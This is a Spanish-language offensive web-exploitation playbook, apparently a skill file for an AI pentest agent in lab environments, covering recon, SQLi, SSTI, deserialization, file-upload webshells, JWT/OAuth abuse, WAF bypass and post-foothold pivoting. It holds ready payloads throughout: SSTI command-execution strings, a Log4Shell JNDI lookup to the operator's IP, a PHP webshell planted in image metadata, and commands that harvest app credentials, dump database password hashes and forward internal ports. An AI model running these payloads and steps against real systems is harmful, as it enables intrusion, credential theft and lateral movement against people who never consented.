# WEB APP & API — HTTP/HTTPS de profundidad máxima

> Para OWASP completo carga además la skill `web-security`. Aquí: flujo orientado a foothold → RCE → shell → pivot.

## Árbol de decisión inicial

```
URL conocida
├─ ¿Solo dominio? → subdomain enum + vhost fuzzing PRIMERO (apps ocultas = superficies sin parchear)
├─ Tech stack detectado (httpx -td / wappalyzer)? → exploits específicos de versión antes que fuzzing genérico
├─ ¿Login form? → default creds → user enum → SQLi/auth bypass → password reset abuse → MFA abuse
├─ ¿API (/api/, swagger.json, GraphQL)? → métodos alternativos + IDOR/BOLA sistemática (ver abajo)
├─ ¿File upload? → extension/content-type/polyglot bypass → webshell → RCE
├─ ¿Auth federada presente (OAuth/SSO/SAML/jwt cookies)? → rama AUTH FEDERADA abajo
└─ ¿WAF visible? → bloque de evasión al final
```

## Enumeración brutal — orden correcto

```bash
httpx -l hosts.txt -tech-detect -title -status-code -follow-redirects      # triaje masivo
ffuf -w raft-large-directories.txt -u http://T/FUZZ -mc 200,301,302,401,403 -recursion -recursion-depth 2
nuclei -u http://T -t exposures/,misconfiguration/,cves/                   # wins rápidas
katana -u http://T -d 3 -js-crawl                                           # JS crawl → endpoints
# Exposiciones de código y backups (alta tasa de éxito real):
# .git/config, .svn/, .DS_Store, backup.zip, index.php.bak, .env, .swp
./gitdumper.sh http://T/.git/ ./repo && cd repo && git log --all            # commits borrados = secrets históricos
gobuster vhost -u http://T -w subdomains.txt --append-domain               # virtual hosts internos
trufflehog filesystem ./dir                                                # secretos en todo lo descargado
```
**JS siempre**: `grep -Eo "(api[_-]?key|secret|token|Bearer)[^,;\"]{0,60}" *.js | sort -u`.

## SQLi a mano (WAF-friendly)

```bash
curl "http://T/page?id=1" vs id=1' vs id=1\"       # 1) punto de inyección
id=1 AND (SELECT 1234)=1234-- -                   # 2) boolean base: igual respuesta
id=1 AND (SELECT 1234)=5678-- -                   #    rompe → boolean-based confirmado
ORDER BY n-- -                                     # 3) columnas → UNION SELECT NULLs...
AND IF(SUBSTRING((SELECT current_user),1,1)='r',SLEEP(3),0)-- -   # 4) blind/time-based
```
Evasión sin esfuerzo: comentarios `/**/`, encoding `%09/%0A`, sin comillas (`CHAR(114)`), `sqlmap --tamper=between,randomcase,charencode --eval` para recomputar tokens anti-CSRF. Regla: nada es SQLi hasta ver `version()` o datos extraídos con output pegado.

## SSTI / Template Injection (rápido y catastrófico cuando existe)

```
Detectores: {{7*7}} ${7*7} <%=7*7 %> #{7*7} {7*7} {{7*'7'}}
49/7777777 en la respuesta = motor identificado. Confirmación con su documentación de escape:
Jinja2: {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
Freemarker: <#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
Thymeleaf/Spring: __${T(java.lang.Runtime).getRuntime().exec("id")}__::..  · Velocity/Twig/Smarty similares
```

## Deserialization → RCE (la gran mina)

| Stack | Trigger | Arsenal |
|---|---|---|
| Java | cualquier endpoint que coma base64/serialized objects, Content-Type `application/x-java-serialized-object` | **ysoserial** payload + JRMP/JNDI (Log4Shell `${jndi:ldap://TU_IP/a}`) |
| PHP | `O:N:"CLASS":...` visible en cookies/inputs | __PHPGGC__ gadget chains; buscar código con `unserialize()` |
| .NET | `ViewState` sin MAC o con MAC conocida, `%3D%3D` blobs | ysoserial.net; machineKey filtrado → RCE total |
| Python | firmado pickle | pickles con os.system |

## File upload → webshell

Extensiones a probar en orden: `.phar` (lo más olvidado) `.php5 .phtml .shtml`; doble extensión (`x.php.jpg`), null byte, content-type spoof, exif polyglot, `.htaccess` para mapear extensión inocente a PHP:
```
# exiftool -Comment='<?php system($_GET["c"]); ?>' s.jpg && mv s.jpg s.php
```
Sin exec de PHP por límites del server? SSI, SVG XSS, o phar deserialization vía otros includes.

## AUTH FEDERADA (OAuth/OIDC/SAML/JWT) — el vector moderno infratestado

```bash
# Tokens primero: decodificar SIEMPRE jwt.io style: header.payload.signature
echo $TOKEN | cut -d. -f1 | base64 -d ; echo ... # alg? jku? kid apuntando a URL?
```
Checklist sistemático (probar TODAS):
- JWT `alg:none` / confusión RS256↔HS256 (firma con public key como HMAC secret)
- `jku`/`kid` apuntando a URL controlada por ti (key confusion, path traversal en kid)
- Claims sin validación: reuso del token, expiración no chequeada, `aud`/`iss` ignorados
- OAuth: `redirect_uri` abierto (token leak a tu host), `state` ausente (CSRF login), flujo implicit → tokens en URL/history, PKCE ausente en móvil → intercept
- CSRF/login: autorización sin confirmación automática = cuenta instantánea víctima→app
- SAML: `XML signature wrapping` (dupli­car Assertion, firma válida original, contenido alterado), XXE en parser, `AllowInsecureXX` configs
- Session fixation/logout ausente / cookies sin `Secure HttpOnly SameSite` → trampolín XSS

## APIs y backends mobile — hunting sistemático

1. Descubrir TODOS los endpoints: `swagger.json`/`openapi.yaml`, GraphQL introspection (`{__schema{types{name fields{name}}}}`), JS bundles.
2. Crear DOS cuentas propias (usuario A y B) con datos propios.
3. Por cada endpoint con ID en path/body: repetir request con el token de A y el ID de B → respuesta con datos de B = **BOLA/IDOR confirmado** (comparar byte a byte).
4. Métodos alternativos: PUT/PATCH/DELETE sobre endpoints aunque el frontend solo use GET; GraphQL: mutations sin rate limit, aliasing/batching para bypass de límites.
5. Al confirmar patrón: masificar con moderación (`ffuf -w <(seq 1 10000)`) solo en 3-5 endpoints de alto valor.

### SPA con shell vacía — recon en DOS capas (no quedarse en el HTML)

Si el HTML inicial es un shell (`<div id="app">`, bundles `index-*.js` >100KB), el crawling
normal no ve NADA: la app monta rutas y menús en JS. Dos capas obligatorias, en este orden:

**Capa estática (siempre primero — harvest de chunks, no lectura del bundle):**

```bash
# Bajar TODOS los chunks (lazy-loaded incluidos) y extraer sin cargar el bundle en contexto:
grep -rhoaE '"/api[^"]+"' js/*.js | sort -u | head -40    # endpoints (NUNCA Read del bundle entero)
grep -rhoaE '.{0,120}("/api[^"]+").{0,200}' js/*.js | head -20   # ventana ancla: contexto del call-site
grep -rhoaE '(params|data|body|payload)\s*:\s*\{' js/*.js | head    # dónde se construyen payloads
```

- Manifest webpack/Vite → lista de chunks; chunk 404 = ajustar el harvest y re-correr (no curl manual uno a uno).
- Rutas del bundle (tablas de router Vue/React) → `routes.txt`: mapa de la superficie ANTES de autenticar.
- Validar con `wc -l`: endpoints/rutas demasiado pocos = regex demasiado estricta → aflojar y re-correr.
- Plantilla ejecutable portable: `resources/scripts/spa_harvest.py` baja HTML→chunks→manifest→lazy-imports y vuelca `endpoints.txt`/`routes.txt` sin cargar bundles en contexto; probarla con `--self-test` (fixture loopback). Receta: `resources/recipes/KB-SPAH-01.md`.

**Capa runtime (sin credenciales — stubs que abren la shell):**

| Puerta de auth | Pregunta | Stub que la neutraliza |
|---|---|---|
| Render gate | ¿cómo sabe la app que estás logueado? | forzar la cookie/localStorage que comprueba (`isLogin`, `getToken`) |
| Interceptor gate | ¿qué código salta a `/login`? | neutralizar el `response_code`/`errno` que dispara el redirect |
| Content gate | ¿de dónde salen menús/permisos? | stub de la respuesta de `menu`/`permission`/`routes` con TODOS los roles |

- Página de módulo EN BLANCO → el menú depende de permisos: reconstruir el **árbol de permisos** (stub con rol alto) y re-capturar hasta ver APIs de módulo (no solo locale/bootstrap).
- **Matriz de parámetros** por endpoint: `path | transporte (query/json/form/graphql/multipart/encrypted) | campos | required | muestra | confianza`. Método: ventana ancla (grep del path → ±120/200 chars), cadena de binding (form→submit→transform→payload), diff de respuestas entre muestras y **reversa de errores** (quitar un campo → el error nombra el campo que faltaba).
- **Definición de recon completo** (todo o nada): haber ENTRADO en la shell (ruta de negocio ≠ `/login`, ojo con hash routing) + matriz de parámetros + APIs de módulo capturadas.

Origen: armonizado de ARTEX `api-recon` (dos capas + tres puertas + matriz de parámetros). La metodología es prestada; los scripts y los stubs se adaptan al target, jamás se copian tal cual.

## Foothold web conseguido → pivot (CHECKLIST FIJO, en orden — no saltar ítems)

Alcance RCE/shell en el servidor web (aunque sea como www-data), ejecutar ESTA lista completa antes de declarar el foothold agotado:

1. **Configs de la app** (credenciales DB + servicios internos + claves): buscar en el directorio de la app y paths típicos del framework:
   ```bash
   # PHP/Laravel/WordPress:  .env · wp-config.php · config/*.php · config/database.php
   # Django/Python:          settings.py · .env · local_settings.py · wsgi.py
   # Rails:                  config/database.yml · .env
   # Node/Express:           .env · config/*.json
   # Java/Spring:            application.properties/yml
   find /var/www -maxdepth 4 \( -name '.env' -o -name 'wp-config.php' -o -name 'settings.py' \
     -o -name 'database.yml' -o -name '*.properties' \) 2>/dev/null
   ```
   Cada credencial encontrada → cred-cache (R6) y reuso cruzado contra TODOS los hosts/servicios del scope.
   **Y si el código fuente es legible** (LFI, `.git` expuesto, shell del servicio): auditoría completa del repo con `resources/recipes/KB-SRC-01.md` — el segundo bug (RCE/deserialización/race/SSRF interno) vive ahí.
2. **Vhosts y servicios localhost-only**: ¿qué más escucha el servidor en 127.0.0.1 que el exterior NO ve?
   ```bash
   ss -tlnp 2>/dev/null || netstat -tlnp        # listeners locales (root o con sudo -l)
   cat /etc/hosts /etc/apache2/sites-enabled/* /etc/nginx/sites-enabled/* 2>/dev/null
   for h in admin internal dev db backup intranet; do curl -s -o /dev/null -w "%{http_code} $h\n" -H "Host: $h.$(hostname -d)" http://127.0.0.1/; done
   ```
   Todo vhost/puerto localhost-only → port-forward (`ssh -L`/chisel/ligolo, ver `modules/red-ops-infra.md` §2) y atacar desde ahí: muchos paneles internos no tienen WAF ni auth fuerte.
3. **Dump de bases de datos y stores locales** (credenciales + contenido para reuso):
   - MySQL/MariaDB: `mysql -u <user_de_la_config> -p<pass> -e 'SHOW DATABASES; SELECT user,authentication_string FROM mysql.user;'` (hashes → crackear offline R15)
   - PostgreSQL: `psql -U <user> -c '\l' -c '\dt'` y `\du` para roles
   - SQLite: `find / -name '*.sqlite*' -o -name '*.db' 2>/dev/null` → `sqlite3 f.db '.tables'` (apps a menudo guardan sesiones/users/flags en el propio .db)
   - Redis: `redis-cli --scan | head` y `redis-cli KEYS '*'` (sesiones a veces planas)
   - Mongo: `mongodump`/`mongo --eval 'show dbs'` si el puerto 27017 local responde
   - Además: ficheros de sesión/plantillas editables (RCE vía template en paneles admin), `/var/log/*` buscando requests de OTROS usuarios (tokens en URLs), log poisoning si LFI + logs escribibles, y crontab/systemd de otros usuarios → `modules/privesc-linux-windows.md`.
   - **Si el sink de inclusión es PHP**: `BTteaLFI` automatiza la cadena completa LFI→RCE (12 técnicas: paths, php://filter, truncation, data://, RFI, SSRF, log-poisoning fallback, pearcmd, CGI/CVE-2024-4577) con OOB integrado — receta `resources/recipes/KB-BTF-01.md`, fila TR-BTF-01 en el tool-registry. Si un filtro mata el payload, ciclar los 14 tamper scripts (encodings/slashes anidadas) antes de dar la ruta por muerta («SIEMPRE HAY CAMINO»).
4. **SSRF desde la app** (`http://127.0.0.1:PORT`, `169.254.169.254`) = escáner de red interna + claves cloud.

## Anti-falso-positivo específico web
- Hallazgo del scanner (nuclei/burp) se verifica manualmente antes de contarlo: PoC propio, output pegado.
- 403 ≠ bloqueado: `X-Forwarded-For/X-Originating-IP/X-Real-IP`, mayús/minúsculas, URL encoding doble, trailing chars (`..;/`, `%2e%2e%2f`), método alternativo (POST↔GET).
- WAF activo: bajar a 1 hilo con delays randomizados; identificarlo por respuestas (cookie names como `cf_`, patrones ModSecurity) y elegir tamper/payload apropiado; en engagements reales respeta ventanas horarias acordadas.

## WAF y reverse-proxy — bypass práctico (orden de ejecución)

Cuando el WAF/front bloquea (403/406 desproporcionado, challenge JS, respuestas cortadas), probar EN ESTE ORDEN — cada técnica mata una clase de filtrado distinta:

1. **Headers de enrutado** (el origen confía en lo que dice el proxy; el WAF a veces no los valida):
   ```bash
   curl -s -o /dev/null -w '%{http_code}\n' -H 'X-Forwarded-For: 127.0.0.1' URL      # IP interna = "local"
   curl -s -o /dev/null -w '%{http_code}\n' -H 'X-Forwarded-For: 10.10.14.x' URL     # IP de la VPN del lab
   for h in X-Original-URL X-Rewrite-URL X-Forwarded-Host X-Host X-Custom-IP-Authorization; do
     curl -s -o /dev/null -w "%{http_code} $h\n" -H "$h: /admin" URL; done            # reescritura de ruta en el front
   ```
   `X-Original-URL`/`X-Rewrite-URL` funcionan cuando el front reescribe la ruta ANTES de que el WAF la vea: la regla bloquea `/FUZZ` pero el origen sirve otra cosa.
2. **Normalización de ruta** (WAF y origen parsean el path DISTINTO — mismo patrón que el smuggling):
   ```bash
   curl -s -o /dev/null -w '%{http_code}\n' URL'..;/admin'        # Tomcat/JBoss: ..;/ salta el prefijo
   curl -s -o /dev/null -w '%{http_code}\n' URL'%2e%2e%2fadmin'   # doble encoding del separador
   curl -s -o /dev/null -w '%{http_code}\n' URL'admin/'           # trailing slash
   curl -s -o /dev/null -w '%{http_code}\n' URL'/%61dmin'         # encoding del primer char
   curl -s -o /dev/null -w '%{http_code}\n' URL'ADMIn'            # case (WAFs a veces case-sensitive)
   ```
3. **Doble encoding / URL-encode del payload**: `%252e%252e%252f`, `%u002e` (IIS), `+` y `%20` intercambiables en query; el WAF decripta UNA vez, el origen dos.
4. **Método y transporte**: cambiar verbo (GET→POST/HEAD/OPTIONS/TRACE/PATCH), `Transfer-Encoding` raro, HTTP/1.0 vs 1.1, y `curl --path-as-is` (que no colapse `../` antes de enviarlo).
5. **Host-header vhost discovery** (el WAF/servidor sirve distinto según Host):
   ```bash
   ffuf -w subdomains.txt -H 'Host: FUZZ.tld' -u http://IP/ -mc 200,301,302,401 -fs <filtro-default>
   # y a mano: curl -H 'Host: interno.tld' http://IP/  → respuesta distinta = vhost oculto detrás del mismo IP
   ```
6. **Payload-level**: part a la mitad (el WAF a veces solo matchea patrones completos), comments intra-payload (`/**/`, `/*!*/` en MySQL), chunked encoding del cuerpo, y fragmentación (multipart/form-data en vez de urlencoded cuando el filtro mira el content-type).

Oráculo anti-FP: un bypass se confirma por CONTENIDO distinto recuperado (marca propia), nunca por el code 200 a secas (R39 — el 200 puede ser la página de challenge del propio WAF).

**Dosier completo de evasión** (fingerprint por vendor Cloudflare/AWS/F5/Imperva/Akamai/Varnish, familias F1–F9 con TE-obfuscation de 8 variantes, CRLF injection, HPPO, differential de parser SSRF, races ×20, prototype pollution): `modules/bypass-matrix.md`. Esta sección es el arranque rápido; el dosier es la matriz entera.

## Request smuggling y rarezas HTTP (cuando hay proxy/frontend)
Detectar: comparar respuestas de `POST` con `Content-Length` vs `Transfer-Encoding` conflictivos (`CL.TE`, `TE.CL`, `TE.TE`) usando tooling estándar del arsenal (Burp Repeater o smuggler.py); visible cuando un front-end y un backend parsean distinto. Alto impacto real: secuestro de peticiones de otros usuarios (incluye sus cookies/autenticaciones).

Secuencia fija de detección+explotación (timing, response stealing, H2.CL/H2.TE, 0.CL, tunnelling, response queue poisoning): `resources/recipes/KB-SMUGGLE-01.md` y `modules/bypass-matrix.md` §B2.

## Config & Headers — misconfig/transporte (QW-1a · WSTG-CONF-06/10/13/14 · ASVS V13)
Fuente-mapa: `regression/proposals-V3/E2_COBERTURA_WSTG_ATT%CK_matriz.md` §4-gap#6 / §6-QW-1.
- **HSTS/transporte (CONF-06):** `curl -sI -k https://T/` → ¿`Strict-Transport-Security` con `max-age` razonable y redirect 80→443? Falta / `max-age=0` = hallazgo de transporte.
- **CSP (CONF-10):** leer `Content-Security-Policy`; buscar `unsafe-inline`/`unsafe-eval`/`*`/nonces reutilizados; test mínimo con `<img onerror>` y ver si el navegador lo bloquea (oráculo R39 en `gui-web-lane.md`).
- **Feature-flag/gates cliente (CONF-13):** grep del bundle por `flag|beta|enable|feature`; si el gate es solo-cliente, el request manual lo salta (decidir server-side).
- **Cache poisoning (CONF-14):** clave-vs-no-clave (`X-Forwarded-Host` que el cache no usa pero el origen sí); comparar respuesta con/sin header; efecto persistente entre usuarios = oráculo `[B]`. Poisoning vs deception, Vary attack, Fat GET y bypass de Cloudflare Armor: `modules/bypass-matrix.md` §B3.
- Anti-FP: un header «de seguridad» PRESENTE no cierra el test — se verifica el EFECTO (policy aplicada), no el rótulo.

## Errores y excepciones — del ruido al oráculo (QW-1b · WSTG-ERRH-01 · Top10 A10 · ASVS V16)
Fuente-mapa: E2 §4-gap#3 / §6-QW-1 · motor-transversal `Motor-Error→Decisión` (F5) en SKILL.md.
- Instrumentar ANTES de declarar «no funciona»: `curl -sv` (STDERR→STDOUT), stack-trace, códigos distintos por-etapa.
- Catálogo de firmas: medir `(status, Content-Length, cuerpo)` de casos-sagrados y decidir por **delta-de-firma** (`#signature-delta-web`).
- Anti-ejemplo R10: cerrar en «not sure why it failed» sin instrumentar = falso-ROJO.
- Fuga de error: stack-traces / `debug=True` / versiones que revelan la capa y a veces secretos (cruzar con deserialización).

## Criptografía y transporte (QW-1c · WSTG-CRYP-01/02/03/04 · ASVS V11/V12 · Top10 A04)
Fuente-mapa: E2 §4-gap#1 / §6-QW-1.
- **TLS débil (CRYP-01):** `nmap --script ssl-enum-ciphers`; TLS1.0/1.1, RC4/3DES, cert expirado/autofirmado/CN-mismatch; en cliente viejo `curl -k` como fallback (lección IDRAC).
- **Padding oracle (CRYP-02):** CBC con errores-distintos-por-descifrado; comparar errores-de-padding ⇒ oráculo R39.
- **Primitivas débiles (CRYP-04):** MD5/SHA1/ECB, hashes sin-salt en respuestas/configs.
- **Canales en claro (CRYP-03):** telnet/FTP/HTTP con credenciales (cruzar `entry-points.md`).
- Nota-honesta (E2 §7): cobertura `parcial` — documenta el test, NO proclama COMPLETO; COMPLETO exige oráculo + control-negativo por-test (R39).

> **Checkpoint-W1 QW-1 (2026-12-07T16:43:31+01:00):** cirugía add-only; post-cambio `python regression/run_eval.py` → `RESULTADO: 17/17 checks superados` · `doctrine_lint.py` → `✓ Doctrina coherente: fórmula única, reglas completas, referencias vivas, índice al día.` (stdout íntegro sellado en `htb-lab/experiment-log.md` ACTA-2026-12-07a-W1).

